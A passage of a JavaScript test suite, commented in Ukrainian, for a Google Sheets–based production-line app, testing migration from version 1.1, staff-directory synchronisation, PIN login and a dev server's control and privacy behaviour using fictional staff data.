  // --- назад у вигляд 1.1 ---
  const ss = P.G.SpreadsheetApp.getActiveSpreadsheet();
  const rebuild = (table, rename = {}) => {
    const name = SCHEMA[table].sheet, old = P.sheet(table), head = old.header().map((t) => rename[t] || t), values = old.values();
    const cols = V11_HEAD[table].map((t) => { const i = head.indexOf(t); assert.ok(i >= 0, table + ': ' + t); return i; });
    const at = P.I.sheetNames().indexOf(name);
    ss.deleteSheet(ss.getSheetByName(name));
    const sh = ss.insertSheet(name, at);
    sh.deleteColumns(cols.length + 1, sh.getMaxColumns() - cols.length);
    const I = P.I.sheet(name);
    values.forEach((row, r) => cols.forEach((i, c) => { const v = r === 0 ? head[i] : row[i]; if (v !== '' && v !== undefined) I.raw(r + 1, c + 1, v); }));
    sh.setFrozenRows(1);
    return sh;
  };
  // «Персонал» 1.1: стовпця «Посада» (текст) не було — роль стояла під заголовком «Посада»
  const staffOld = P.sheet('staff'), posCol = staffOld.col('Посада');
  for (let r = 2; r <= staffOld.lastRow; r++) staffOld.raw(r, posCol, '');
  staffOld.raw(1, posCol, 'Посада (текст 1.2)');
  const st = rebuild('staff', { 'Роль в обліку': 'Посада' });
  st.getRange(2, 3, st.getMaxRows() - 1, 1).setDataValidation(P.G.SpreadsheetApp.newDataValidation().requireValueInList(Object.values(LABELS.role), true).setAllowInvalid(true).build());
  st.getRange(2, 6, st.getMaxRows() - 1, 1).setNumberFormat('@');
  P.sheet('staff').type(6, 3, 'Бригадир');                       // у 1.1 у клітинку «Посада» можна було вписати й свій текст
  for (const t of ['events', 'checks', 'works', 'readings']) rebuild(t);
  const S = P.sheet('settings');
  for (let r = S.lastRow; r >= 2; r--) if (!V11_SETTINGS.includes(S.cell(r, 1))) S.deleteRows(r);
  P.G.PropertiesService.getScriptProperties().deleteProperty('AUTH_SECRET');
  P.I.logs.length = 0;
  P.I.resetCalls();
  return P;
}

describe('оновлення з версії 1.1: таблиця старого вигляду', () => {
  test('вихідний стан — саме вигляд 1.1 (заголовки, параметри, роль під «Посада», без AUTH_SECRET)', () => {
    const P = v11Project();
    for (const t of Object.keys(V11_HEAD)) {
      assert.deepEqual(P.sheet(t).header(), V11_HEAD[t], t);
      assert.equal(P.sheet(t).maxColumns, V11_HEAD[t].length, t);
    }
    for (const t of TABLES.filter((x) => !V11_HEAD[x])) assert.deepEqual(P.sheet(t).header(), SCHEMA[t].cols.map((c) => c.t), t + ': у 1.2 не змінювався');
    assert.deepEqual(P.rows('settings').map((x) => x['Параметр']), V11_SETTINGS);
    assert.deepEqual(P.rows('staff').map((x) => [x.ID, x['Посада'], x.PIN, x['Активний']]),
      [['S1', 'Оператор', '0427', true], ['S2', 'Керівник', '13579', true], ['S3', 'Механік', '', true], ['S4', 'Наладчик', '', false], ['S5', 'Бригадир', '2468', true]]);
    assert.equal(P.sheet('staff').validationAt(2, 3).type, 'VALUE_IN_LIST');
    assert.deepEqual([P.rows('events').length, P.rows('checks').length, P.rows('works').length, P.rows('readings').length], [3, 1, 1, 1]);
    assert.deepEqual(Object.keys(P.I.properties()).sort(), ['ADMIN_PIN', 'API_TOKEN', 'DAILY_TRIGGER']);
  });

  test('нові Core.gs і Server.gs уже вставлено, setup ще не запускали: планшети працюють, PIN діють, роль береться з «Посада»', () => {
    const P = v11Project();
    const b = P.ok(P.call('bootstrap'));
    assert.equal(b.version, '1.3.0');
    assert.equal(b.settings.staff_ref, false);
    assert.equal(b.settings.company, 'ТОВ «Стара версія»');
    assert.deepEqual(b.staff.map((s) => [s.id, s.role, s.has_pin, s.can_use, s.can_admin]),
      [['S1', 'operator', true, true, false], ['S2', 'manager', true, true, true], ['S3', 'mechanic', false, true, false], ['S5', 'operator', true, true, false]]);
    assert.equal(b.status.L1.state, 'run');
    assert.match(P.I.properties().AUTH_SECRET, /^[0-9a-f]{64}$/, 'секрет підпису створено за першої потреби');
    assert.equal(P.ok(login(P, 'S1', '0427')).level, 'pin', 'PIN із нулем на початку зберігся');
    assert.equal(login(P, 'S1', '427').error, 'BAD_PIN');
    assert.equal(P.ok(login(P, 'S3')).level, 'none');
    assert.equal(P.ok(P.admin('admin_check')).ok, true, 'PIN керівника (тепер аварійний) діє');
    const mgr = P.ok(adminLogin(P, 'S2', '13579'));
    assert.equal(mgr.admin, true);
    assert.equal(P.ok(as(P, mgr.token, 'admin_check')).ok, true, 'керівник зі старого списку може увійти особисто');
    // запис у журнал старого вигляду: потрібні стовпці дописуються праворуч, старі рядки цілі
    const before = P.rows('events');
    P.advance(HOUR);
    P.ok(as(P, P.ok(login(P, 'S1', '0427')).token, 'event', { id: 'e4', ts: P.iso(), line_id: 'L1', state: 'stop', reason: 'Перерва', operator: 'Олена Коваленко', staff_id: 'S1' }, 'Планшет лінії 1'));
    assert.deepEqual(P.sheet('events').header(), [...V11_HEAD.events, ...V12_ADDED.events]);
    assert.equal(P.row('events', 'e4')['Підтвердження особи'], 'PIN');
    const pick = (row) => V11_HEAD.events.map((t) => (isDateV(row[t]) ? row[t].toISOString() : row[t]));
    assert.deepEqual(P.rows('events').slice(0, 3).map(pick), before.map(pick));
    assert.equal(P.ok(P.call('line', { line_id: 'L1', days: 2 })).events.length, 3, 'e1, e3, e4 (e2 анульовано)');
  });

  test('setup(): нові стовпці й параметри додано, люди, PIN і журнали збережено, роль скопійовано в «Роль в обліку»; повторний запуск нічого не змінює', () => {
    const P = v11Project();
    const token = P.token, pin = P.pin;
    const old = {};
    for (const t of Object.keys(V11_HEAD)) old[t] = P.rows(t);
    const oldSettings = P.rows('settings');
    const r = J(P.G.setup());
    assert.equal(r.ok, true);
    assert.deepEqual(r.created, [], 'усі аркуші вже були');
    const added = LinesCore.SETTINGS_META.filter((m) => !m.service && !V11_SETTINGS.includes(m.key)).map((m) => m.key);
    assert.deepEqual(added, ['staff_source', 'staff_ref_employees', 'staff_ref_positions', 'roles_use', 'roles_admin', 'roles_notify', 'pin_policy', 'operator_session_hours',
      'sensor_stop_sec', 'sensor_start_count', 'sensor_offline_min', 'sensor_block_sec', 'sensor_tail_sec', 'sensor_resume_sec', 'sensor_confirm_sec']);
    assert.equal(r.settings_added, added.length);
    assert.equal(r.roles_copied, 4);
    assert.equal(r.staff_sync, null);
    assert.deepEqual(r.generated, [], 'токен і PIN керівника — ті самі');
    assert.equal(P.token, token);
    assert.equal(P.pin, pin);
    assert.match(P.I.properties().AUTH_SECRET, /^[0-9a-f]{64}$/);
    assert.match(r.message, /Аркуш «Персонал»: роль перенесено зі стовпця «Посада» у «Роль в обліку» — рядків: 4\./);
    assert.match(r.message, /Налаштувань додано: 15\./);
    assert.match(r.message, /Підключити довідник персоналу/);
    // заголовки: старі стовпці на своїх місцях, нові — праворуч; сітка — під нову ширину
    for (const t of Object.keys(V11_HEAD)) {
      assert.deepEqual(P.sheet(t).header(), [...V11_HEAD[t], ...V12_ADDED[t]], t);
      assert.equal(P.sheet(t).maxColumns, V11_HEAD[t].length + V12_ADDED[t].length, t);
      assert.deepEqual([...P.sheet(t).header()].sort(), SCHEMA[t].cols.map((c) => c.t).sort(), t + ': усі стовпці схеми 1.2');
    }
    // жоден старий рядок не змінився (старі стовпці), нові стовпці старих рядків журналів — порожні
    const iso = (v) => (isDateV(v) ? v.toISOString() : v);
    for (const t of Object.keys(V11_HEAD)) {
      const now = P.rows(t);
      assert.equal(now.length, old[t].length, t);
      now.forEach((row, i) => {
        assert.deepEqual(V11_HEAD[t].map((k) => iso(row[k])), V11_HEAD[t].map((k) => iso(old[t][i][k])), t + ' рядок ' + (i + 2));
        if (t !== 'staff') assert.deepEqual(V12_ADDED[t].map((k) => row[k]), V12_ADDED[t].map(() => ''), t + ' рядок ' + (i + 2) + ': нові стовпці');
      });
    }
    // «Персонал»: PIN збережено текстом, роль — тепер у «Роль в обліку», «Посада» — як була
    assert.deepEqual(P.rows('staff').map((x) => [x.ID, x['ПІБ'], x['Посада'], x['Роль в обліку'], x.PIN, x['PIN (хеш)'], x['Джерело'], x['Лінії'], x['Активний']]), [
      ['S1', 'Олена Коваленко', 'Оператор', 'Оператор', '0427', '', '', 'L1', true],
      ['S2', 'Ірина Майстер', 'Керівник', 'Керівник', '13579', '', '', '', true],
      ['S3', 'Віктор Мельник', 'Механік', 'Механік', '', '', '', 'L1', true],
      ['S4', 'Петро Колишній', 'Наладчик', 'Наладчик', '', '', '', '', false],
      ['S5', 'Степан Бригадир', 'Бригадир', '', '2468', '', '', 'L1', true]]);
    const ST = P.sheet('staff');
    assert.equal(ST.validationAt(2, ST.col('Посада')), null, 'старий список ролей зі стовпця «Посада» знято — тепер це довільний текст');
    assert.deepEqual(ST.validationAt(2, ST.col('Роль в обліку')).values, Object.values(LABELS.role));
    assert.equal(ST.formatAt(2, ST.col('PIN')), '@');
    assert.equal(ST.formatAt(2, ST.col('PIN (хеш)')), '@');
    assert.match(ST.noteAt(1, ST.col('PIN (хеш)')), /ключований хеш PIN/);
    assert.equal(ST.styleAt(1, ST.col('Джерело'), 'background'), '#d9d9d9');
    assert.deepEqual(ST.validationAt(2, ST.col('Джерело')).values, Object.values(LABELS.staff_source));
    assert.deepEqual(P.sheet('events').validationAt(2, P.sheet('events').col('Підтвердження особи')).values, Object.values(LABELS.auth));
    // «Налаштування»: старі значення на місці, нові параметри — з типовими значеннями й описом
    const S = P.rows('settings');
    assert.deepEqual(S.slice(0, V11_SETTINGS.length), oldSettings);
    assert.deepEqual(S.slice(V11_SETTINGS.length).map((x) => x['Параметр']), added);
    assert.ok(S.every((x) => x['Опис']));
    assert.equal(setting(P, 'company'), 'ТОВ «Стара версія»');
    assert.equal(setting(P, 'staff_source'), '');
    assert.equal(setting(P, 'roles_admin'), 'line.admin mech.admin admin');
    assert.equal(setting(P, 'pin_policy'), 'if_set');
    // повторний setup — без змін
    const snap = () => JSON.stringify(P.I.sheetNames().map((n) => P.I.sheet(n).values()));
    const cells = snap();
    const r2 = J(P.G.setup());
    assert.deepEqual([r2.created.length, r2.settings_added, r2.roles_copied, r2.generated.length], [0, 0, 0, 0]);
    assert.doesNotMatch(r2.message, /роль перенесено/);
    assert.equal(snap(), cells);
    for (const t of Object.keys(V11_HEAD)) assert.deepEqual(P.sheet(t).header(), [...V11_HEAD[t], ...V12_ADDED[t]], t);
  });

  test('після оновлення: ролі й PIN діють, керівник входить особисто, нові записи мають підтвердження особи; довідник підключається до аркуша старого вигляду', () => {
    const P = v11Project();
    P.G.setup();
    const b = P.ok(P.admin('bootstrap'));
    assert.deepEqual(b.staff.map((s) => [s.id, s.role, s.position, s.source, s.has_pin, s.can_admin, s.active]), [
      ['S1', 'operator', 'Оператор', 'manual', true, false, true], ['S2', 'manager', 'Керівник', 'manual', true, true, true],
      ['S3', 'mechanic', 'Механік', 'manual', false, false, true], ['S4', 'setter', 'Наладчик', 'manual', false, false, false],
      ['S5', 'operator', 'Бригадир', 'manual', true, false, true]]);
    assert.deepEqual(b.config_issues.filter((x) => x.table === 'staff'), [], 'до персоналу зауважень немає');
    assert.equal(b.status.L1.state, 'run');
    assert.equal(b.due.find((d) => d.rule_id === 'R1').status, 'ok', 'ТО-1 зі старого журналу враховано');
    assert.equal(P.ok(login(P, 'S1', '0427')).level, 'pin');
    assert.equal(P.ok(login(P, 'S5', '2468')).level, 'pin');
    const mgr = P.ok(adminLogin(P, 'S2', '13579'));
    assert.equal(mgr.admin, true);
    // керівник (особистий вхід): «Посада» тепер довільний текст, роль — окремо
    P.ok(as(P, mgr.token, 'save', { table: 'staff', row: { id: 'S5', role: 'setter', position: 'Бригадир зміни' } }));
    assert.deepEqual([P.row('staff', 'S5')['Посада'], P.row('staff', 'S5')['Роль в обліку'], P.row('staff', 'S5').PIN], ['Бригадир зміни', 'Наладчик', '2468']);
    P.ok(as(P, mgr.token, 'save', { table: 'staff', row: { id: 'S6', name: 'Нова Людина', role: 'operator', position: 'Оператор лінії', line_ids: 'L1', pin: '0042' } }));
    assert.deepEqual([P.row('staff', 'S6')['Посада'], P.row('staff', 'S6')['Роль в обліку'], P.row('staff', 'S6').PIN, P.row('staff', 'S6')['Джерело']], ['Оператор лінії', 'Оператор', '0042', 'Вручну']);
    assert.equal(P.ok(login(P, 'S6', '0042')).level, 'pin');
    // нові записи: підтвердження особи, виконавець, хто анулював — у дописаних стовпцях
    P.advance(HOUR);
    const op = P.ok(login(P, 'S1', '0427')).token;
    P.ok(as(P, op, 'event', { id: 'e4', ts: P.iso(), line_id: 'L1', state: 'stop', reason: 'Перерва', operator: 'Олена Коваленко', staff_id: 'S1' }, 'Планшет лінії 1'));
    P.ok(as(P, op, 'reading', { id: 'r2', ts: P.iso(), meter_id: 'M1', value: 900, operator: 'Олена Коваленко', staff_id: 'S1' }, 'Планшет лінії 1'));
    P.ok(as(P, mgr.token, 'work', { id: 'w2', ts: P.iso(), line_id: 'L1', work_type: 'repair', title: 'Заміна датчика', performer: 'Віктор Мельник', performer_id: 'S3', staff_id: 'S2', duration_min: 20 }));
    P.ok(as(P, mgr.token, 'void', { table: 'events', id: 'e4', note: 'Помилка' }));
    assert.deepEqual([P.row('events', 'e4')['Підтвердження особи'], P.row('events', 'e4')['Анульовано'], P.row('events', 'e4')['Хто анулював']], ['PIN', true, 'Ірина Майстер']);
    assert.deepEqual([P.row('readings', 'r2')['ID працівника'], P.row('readings', 'r2')['Підтвердження особи']], ['S1', 'PIN']);
    assert.deepEqual([P.row('works', 'w2')['ID виконавця'], P.row('works', 'w2')['ID працівника'], P.row('works', 'w2')['Підтвердження особи']], ['S3', 'S2', 'PIN']);
    assert.equal(P.row('events', 'e2')['Хто анулював'], '', 'старе анулювання — без імені');
    const h = P.ok(P.admin('history', {}));
    assert.ok(h.events.some((e) => e.id === 'e1') && h.events.some((e) => e.id === 'e4'), 'старі й нові записи — в одному журналі');
    assert.equal(J(P.G.hourlyJob()).ok, true);
    assert.equal(J(P.G.dailyJob()).ok, true);
    // довідник підключається й до аркуша «Персонал» зі стовпцями в порядку 1.1: хеш PIN — у «PIN (хеш)», не в «PIN»
    P.ref = addRef(P);
    const sync = P.ok(as(P, mgr.token, 'settings_save', { values: { staff_source: REF.url } })).staff_sync;
    assert.deepEqual([sync.active, sync.added, sync.with_pin], [11, 11, 9]);
    assert.deepEqual(P.sheet('staff').header(), [...V11_HEAD.staff, ...V12_ADDED.staff]);
    const e101 = P.row('staff', 'E-101');
    assert.deepEqual([e101['ПІБ'], e101['Посада'], e101['Роль в обліку'], e101.PIN, e101['Джерело'], e101['ID посади']], [refPerson('E-101').name, 'Оператор лінії', 'Оператор', '', 'Довідник', 'POS-010']);
    assert.match(e101['PIN (хеш)'], /^[0-9a-f]{64}$/);
    assert.equal(P.row('staff', 'S1').PIN, '0427', 'ручні рядки не чіпаються');
    assert.equal(P.ok(login(P, 'E-101', '0427')).level, 'pin');
    assert.equal(login(P, 'S1', '0427').error, 'NOT_FOUND', 'у режимі довідника ручні люди не діють');
    // приватність — і на аркуші старого вигляду (ручні PIN 0427 / 2468 збігаються з PIN довідника — перевіряємо решту)
    const text = P.I.sheetNames().map((n) => JSON.stringify(P.I.sheet(n).values())).join('\n');
    assert.ok(!REF.sentinel.test(text));
    for (const pin of ['13572468', '1122', '3344', '5566', '7788', '9900', '1212', '4545']) assert.ok(!pinInText(text, pin), 'PIN ' + pin);
  });
});

/* ================================================================== v1.2: dev-server з вигаданим довідником */

describe('dev-server: вигаданий довідник персоналу (--ref / startDevServer({ref: true}))', () => {
  const exec = (srv, body) => fetch(srv.endpoint, { method: 'POST', headers: { 'Content-Type': 'text/plain;charset=utf-8' },
    body: JSON.stringify({ token: srv.token, device: 'Тест', ...body }) }).then((r) => r.json());
  const control = (srv, cmd) => fetch(srv.url + '__control', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(cmd) })
    .then(async (r) => ({ status: r.status, ...(await r.json()) }));
  const get = (srv, path) => fetch(srv.url + path).then(async (r) => ({ status: r.status, text: await r.clone().text(), ...(await r.json()) }));

  test('REF_DEMO: довідник вигаданий, самоузгоджений і незмінний (12 людей, 6 посад, «чутливі» стовпці з позначками)', () => {
    assert.equal(REF.people.length, 12);
    assert.equal(REF.positions.length, 6);
    assert.ok(Object.isFrozen(REF) && Object.isFrozen(REF.people) && Object.isFrozen(REF.people[0]) && Object.isFrozen(REF.people[0].roles) && Object.isFrozen(REF.positions[0]));
    assert.equal(REF.url, 'https://docs.google.com/spreadsheets/d/' + REF.id + '/edit');
    assert.equal(LinesCore.util.sheetId(REF.url), REF.id);
    assert.match(REF.id, /FAKE/);
    assert.deepEqual(REF.sheets, { employees: '_REF_Employees', positions: '_REF_Positions' });
    const use = LinesCore.DEFAULT_SETTINGS.roles_use.split(' '), adm = LinesCore.DEFAULT_SETTINGS.roles_admin.split(' ');
    for (const x of REF.people) {
      const pos = REF.positions.find((q) => q.pos_id === x.pos_id);
      assert.ok(pos, x.id);
      assert.deepEqual([x.position, x.department], [pos.name, pos.department], x.id);
      const del = x.roles_del.split(' ').filter(Boolean);
      const roles = [...new Set([...pos.roles.split(' '), ...x.roles_add.split(' ')].filter((r) => r && !del.includes(r)))].sort();
      assert.deepEqual([...x.roles], roles, x.id + ': діючі ролі = ролі посади + додаткові − відібрані');
      assert.equal(x.active, x.status === 'Активний', x.id);
      assert.equal(x.has_pin, x.active && !!x.pin, x.id);
      assert.equal(x.can_use, x.active && roles.some((r) => use.includes(r)), x.id + ': can_use');
      assert.equal(x.can_admin, x.active && roles.some((r) => adm.includes(r)), x.id + ': can_admin');
      assert.match(x.pin, /^(\d{4,8})?$/, x.id);
      assert.ok(!x.email || /@example\.com$/.test(x.email), x.id + ': пошта — лише example.com');
      for (const k of ['phone', 'birth', 'password']) assert.match(x[k], REF.sentinel, x.id + ': ' + k);
      assert.match(x.id, /^E-1\d\d$/);
    }
    const act = REF.people.filter((x) => x.active);
    assert.deepEqual([act.length, act.filter((x) => x.has_pin).length, act.filter((x) => x.can_use).length, act.filter((x) => x.can_admin).length], [11, 9, 10, 2]);
    assert.ok(act.some((x) => !x.pin), 'є людина без PIN');
    assert.ok(REF.people.some((x) => !x.active && x.pin), 'є звільнений із PIN');
    assert.equal(new Set(REF_PINS).size, REF_PINS.length, 'PIN різні — тести відрізняють людей за PIN');
    assert.ok(REF_PINS.some((p) => p[0] === '0') && REF_PINS.some((p) => p.length === 8));
    // аркуші: над заголовками працівників — рядок-назва; PIN однієї людини — число (як буває в таблицях)
    const v = refDemoSheets();
    assert.deepEqual(Object.keys(v), ['_REF_Employees', '_REF_Positions']);
    assert.equal(v._REF_Employees.length, 2 + 12);
    assert.equal(v._REF_Employees[0].length, 1);
    assert.deepEqual(v._REF_Employees[1], ['emp_id', 'ПІБ повне', 'ПІБ короткий', 'pos_id', 'Статус', 'Email', 'Телефон', 'Дата народження', 'PIN', 'Пароль', 'Ролі додатково', 'Ролі відібрані']);
    assert.deepEqual(v._REF_Positions[0], ['pos_id', 'Назва посади', 'Підрозділ', 'Ролі типові']);
    assert.equal(v._REF_Positions.length, 1 + 6);
    assert.strictEqual(v._REF_Employees[2 + 1][8], 2468);
    assert.strictEqual(v._REF_Employees[2][8], '0427');
    assert.notEqual(refDemoSheets()._REF_Employees, v._REF_Employees, 'щоразу нові масиви');
    // власні списки людей / посад
    const own = refDemoSheets([{ id: 'X-1', name: 'Тест Тестович', pos_id: 'P-1', active: false }], [{ pos_id: 'P-1', name: 'Посада', roles: 'line.use' }]);
    assert.deepEqual(own._REF_Employees[2], ['X-1', 'Тест Тестович', '', 'P-1', 'Звільнений', '', '', '', '', '', '', '']);
    assert.deepEqual(own._REF_Positions[1], ['P-1', 'Посада', '', 'line.use']);
  });

  test('{ref: true}: довідник підключено й синхронізовано; вхід із PIN через /exec; правки довідника й синхронізація через /__control; /__sheets?book=ref', async () => {
    const srv = await startDevServer({ port: 0, quiet: true, ref: true, seed: true, token: 'tok-ref-test', adminPin: '987654' });
    try {
      assert.deepEqual(srv.staffSync, { ok: true, total: 12, active: 11, added: 11, updated: 0, deactivated: 0, with_pin: 9, can_use: 10, can_admin: 2, issues: 0 });
      assert.deepEqual(Object.keys(srv.ref).sort(), ['edit', 'id', 'sheets', 'state', 'sync', 'url']);
      assert.deepEqual([srv.ref.id, srv.ref.url], [REF.id, REF.url]);
      assert.deepEqual(srv.ref.state(), { people: 12, positions: 6, access: true });
      // /exec
      assert.equal((await exec(srv, { action: 'ping' })).server, '1.3.0');
      const b = await exec(srv, { action: 'bootstrap' });
      assert.equal(b.ok, true);
      assert.equal(b.settings.staff_ref, true);
      assert.equal(b.staff.length, 10, 'на планшеті — лише ті, хто може працювати на лініях');
      assert.ok(b.staff.every((s) => /^E-1\d\d$/.test(s.id)), 'демо-людей seed у режимі довідника не видно');
      assert.equal('staff_source' in b.settings, false);
      const lg = await exec(srv, { action: 'login', staff_id: 'E-105', pin: '1122', scope: 'admin' });
      assert.deepEqual([lg.ok, lg.level, lg.admin, lg.staff.name], [true, 'pin', true, refPerson('E-105').name]);
      assert.equal((await exec(srv, { action: 'login', staff_id: 'E-105', pin: '0000' })).error, 'BAD_PIN');
      assert.equal((await exec(srv, { action: 'login', staff_id: 'E-112', pin: '4545' })).error, 'NOT_FOUND');
      assert.equal((await exec(srv, { action: 'admin_check', op_token: lg.token })).ok, true, 'керівник — особистим токеном');
      assert.equal((await exec(srv, { action: 'admin_check', admin: '987654' })).ok, true, 'аварійний PIN власника');
      assert.equal((await exec(srv, { action: 'admin_check' })).error, 'ADMIN_REQUIRED');
      // клієнт не може підсунути свій довідник
      const fake = await exec(srv, { action: 'staff_sync', op_token: lg.token, _ref: { employees: [['emp_id', 'ПІБ повне', 'Статус', 'pos_id', 'PIN'], ['HACK-1', 'Зловмисник', 'Активний', 'POS-030', '0000']], positions: [['pos_id', 'Ролі типові'], ['POS-030', 'admin']] } });
      assert.deepEqual([fake.ok, fake.active, fake.added], [true, 11, 0]);
      assert.equal((await exec(srv, { action: 'login', staff_id: 'HACK-1', pin: '0000' })).error, 'NOT_FOUND');
      // правки довідника: POST /__control {"ref": …} (+ "sync": true — одразу оновити персонал)
      let c = await control(srv, { ref: { set: { 'E-103': { pin: '8642' }, 'E-101': { status: 'Звільнений' } }, add: [{ id: 'E-900', name: 'Додана Тестова Людина', pos_id: 'POS-020', pin: '9090' }] }, sync: true });
      assert.equal(c.status, 200);
      assert.deepEqual(c.ref, { people: 13, positions: 6, access: true });
      assert.equal(c.sync.ok, true);
      assert.deepEqual(c.sync.staff_sync, { ok: true, total: 13, active: 11, added: 1, updated: 0, deactivated: 1, with_pin: 10, can_use: 10, can_admin: 2, issues: 0 });
      assert.equal((await exec(srv, { action: 'login', staff_id: 'E-103', pin: '8642' })).level, 'pin');
      assert.equal((await exec(srv, { action: 'login', staff_id: 'E-900', pin: '9090' })).staff.position, 'Наладчик');
      assert.equal((await exec(srv, { action: 'login', staff_id: 'E-101', pin: '0427' })).error, 'NOT_FOUND');
      // без "sync" зміна чекає на синхронізацію: {"run":"hourlyJob"} або «Оновити зараз» у застосунку
      c = await control(srv, { ref: { positions: { 'POS-060': { roles: 'stock.use line.use' } }, remove: ['E-900'] } });
      assert.deepEqual(c.ref, { people: 12, positions: 6, access: true });
      assert.equal('sync' in c, false);
      assert.equal((await exec(srv, { action: 'login', staff_id: 'E-110', pin: '9900' })).error, 'NO_ACCESS');
      c = await control(srv, { run: 'hourlyJob' });
      assert.equal(c.result.staff_sync.ok, true);
      assert.equal((await exec(srv, { action: 'login', staff_id: 'E-110', pin: '9900' })).level, 'pin', 'комірникам дали роль line.use');
      assert.equal((await exec(srv, { action: 'login', staff_id: 'E-900', pin: '9090' })).error, 'NOT_FOUND');
      // зламаний довідник: «немає доступу», видалений аркуш, зіпсовані заголовки → зрозуміла причина, персонал — попередній
      c = await control(srv, { ref: { access: false }, sync: true });
      assert.deepEqual([c.ref.access, c.sync.ok], [false, false]);
      assert.match(c.sync.message, /^Персонал не оновлено\. Не вдалося відкрити довідник персоналу/);
      const viaApi = await exec(srv, { action: 'staff_sync', admin: '987654' });
      assert.equal(viaApi.error, 'BAD_REQUEST');
      assert.match(viaApi.message, /немає доступу/);
      c = await control(srv, { ref: { access: true, values: { _REF_Employees: [['emp_id', 'ПІБ повне'], ['E-101', 'Хтось']] } }, sync: true });
      assert.match(c.sync.message, /немає стовпця/);
      c = await control(srv, { ref: { set: {}, dropSheet: '_REF_Positions' }, sync: true });
      assert.match(c.sync.message, /немає аркуша «_REF_Positions»/);
      assert.equal((await exec(srv, { action: 'login', staff_id: 'E-105', pin: '1122' })).level, 'pin');
      c = await control(srv, { ref: { reset: true }, sync: true });
      assert.deepEqual(c.ref, { people: 12, positions: 6, access: true });
      assert.deepEqual([c.sync.ok, c.sync.staff_sync.active, c.sync.staff_sync.with_pin], [true, 11, 9]);
      assert.equal(srv.ref.sync().ok, true);
      assert.deepEqual(srv.ref.edit({ set: { 'E-108': { pin: '1357' } } }), { people: 12, positions: 6, access: true });
      assert.equal(srv.run('syncStaffNow').staff_sync.with_pin, 10);
      // помилки команд
      assert.deepEqual([(await control(srv, { ref: { set: { 'E-999': { pin: '1' } } } })).status, (await control(srv, { ref: 'x' })).status, (await control(srv, { ref: { add: {} } })).status], [400, 400, 400]);
      // GET /__sheets?book=ref — аркуші довідника (заголовки — з рядка заголовків, не з рядка-назви)
      let s = await get(srv, '__sheets?book=ref');
      assert.equal(s.status, 200);
      assert.deepEqual([s.ok, s.book, s.names], [true, 'ref', ['_REF_Employees', '_REF_Positions']]);
      assert.equal(s.sheets._REF_Employees.rows.length, 12);
      s = await get(srv, '__sheets?book=ref&name=_REF_Employees&values=1');
      assert.equal(s.sheet.header[0], 'emp_id');
      assert.deepEqual([s.sheet.rows.length, s.sheet.values.length], [12, 14]);
      assert.equal(s.sheet.rows.find((x) => x.emp_id === 'E-108').PIN, '1357');
      assert.equal(s.sheet.rows.find((x) => x.emp_id === 'E-102').PIN, 2468);
      assert.deepEqual(srv.ref.sheets('_REF_Positions').rows.map((x) => x.pos_id), REF.positions.map((x) => x.pos_id));
      assert.equal((await get(srv, '__sheets?book=ref&name=Немає')).status, 404);
      assert.equal((await get(srv, '__sheets?book=other')).status, 404);
      const staffRows = (await get(srv, '__sheets?book=main&name=' + encodeURIComponent(SCHEMA.staff.sheet))).sheet.rows;
      assert.equal(staffRows.filter((x) => /^E-\d+$/.test(x.ID)).length, 12, 'основна таблиця — як і раніше: 11 активних із довідника + вимкнена E-900');
      assert.ok(staffRows.some((x) => !/^E-\d+$/.test(x.ID) && x['Джерело'] !== 'Довідник'), 'демо-люди seed лишилися на аркуші (у режимі довідника не діють)');
      // основна таблиця: без PIN і «чутливих» значень довідника; хеші — лише в «PIN (хеш)»
      const main = await get(srv, '__sheets?values=1');
      assert.equal(main.status, 200);
      assert.ok(!REF.sentinel.test(main.text));
      const hashCol = main.sheets[SCHEMA.staff.sheet].header.indexOf('PIN (хеш)');
      for (const [name, sh] of Object.entries(main.sheets)) {
        sh.values.forEach((row, ri) => row.forEach((v, ci) => {
          if (name === SCHEMA.staff.sheet && ci === hashCol) return;
          assert.ok(!/^[0-9a-f]{64}$/.test(String(v)), name + ': хеш поза «PIN (хеш)» (R' + (ri + 1) + 'C' + (ci + 1) + ')');
          if (name !== SCHEMA.staff.sheet || !/^S\d/.test(String(row[0]))) for (const pin of ['13572468', '1122', '3344', '5566', '7788', '9900', '1212', '4545', '8642', '1357']) assert.notEqual(String(v).trim(), pin, name + ': PIN ' + pin);
        }));
      }
      // стан сервера — без токена, PIN, секрету; відповіді /exec — без секрету підпису
      const state = await get(srv, '__control');
      const secret = srv.project.inspect.properties().AUTH_SECRET;
      assert.match(secret, /^[0-9a-f]{64}$/);
      for (const text of [state.text, JSON.stringify(c), JSON.stringify(await exec(srv, { action: 'bootstrap', admin: '987654' })), JSON.stringify(lg), JSON.stringify(await get(srv, '__requests'))]) {
        assert.ok(!text.includes(secret), 'секрет підпису');
        assert.ok(!text.includes('987654') && !text.includes('tok-ref-test'), 'токен / PIN власника');
      }
      // reset: нова таблиця й початковий довідник, знову підключений
      srv.ref.edit({ remove: ['E-102', 'E-103'] });
      srv.reset({ seed: false });
      assert.deepEqual(srv.ref.state(), { people: 12, positions: 6, access: true });
      assert.equal(srv.staffSync.active, 11);
      assert.notEqual(srv.project.inspect.properties().AUTH_SECRET, secret, 'нова таблиця — новий секрет');
      assert.equal((await exec(srv, { action: 'admin_check', op_token: lg.token })).error, 'ADMIN_REQUIRED', 'старі токени після reset не діють');
      assert.equal((await exec(srv, { action: 'login', staff_id: 'E-102', pin: '2468' })).level, 'pin', 'PIN-число з довідника');
      c = await control(srv, { reset: true, seed: true, sync: true });
      assert.deepEqual([c.reset, c.sync.ok], [true, true]);
    } finally {
      await srv.close();
    }
  });

  test('без ref: усе як раніше — довідника немає, команди ref / sync і ?book=ref відхиляються', async () => {
    const srv = await startDevServer({ port: 0, quiet: true, seed: true });
    try {
      assert.equal(srv.ref, null);
      assert.equal(srv.staffSync, null);
      const b = await exec(srv, { action: 'bootstrap' });
      assert.equal(b.settings.staff_ref, false);
      assert.ok(b.staff.length >= 1);
      let c = await control(srv, { ref: { reset: true } });
      assert.deepEqual([c.status, c.error], [400, 'BAD_REQUEST']);
      assert.match(c.message, /--ref/);
      c = await control(srv, { sync: true });
      assert.equal(c.status, 400);
      const s = await get(srv, '__sheets?book=ref');
      assert.deepEqual([s.status, s.error], [404, 'NOT_FOUND']);
      assert.equal((await get(srv, '__sheets')).ok, true);
      assert.equal(srv.run('syncStaffNow').ok, false, 'довідник не підключено');
      assert.deepEqual(Object.keys(await get(srv, '__control')).filter((k) => /ref|sync/.test(k)), []);
      // вхід працівника з PIN працює й без довідника (ручний режим)
      const st = srv.sheets(SCHEMA.staff.sheet).rows;
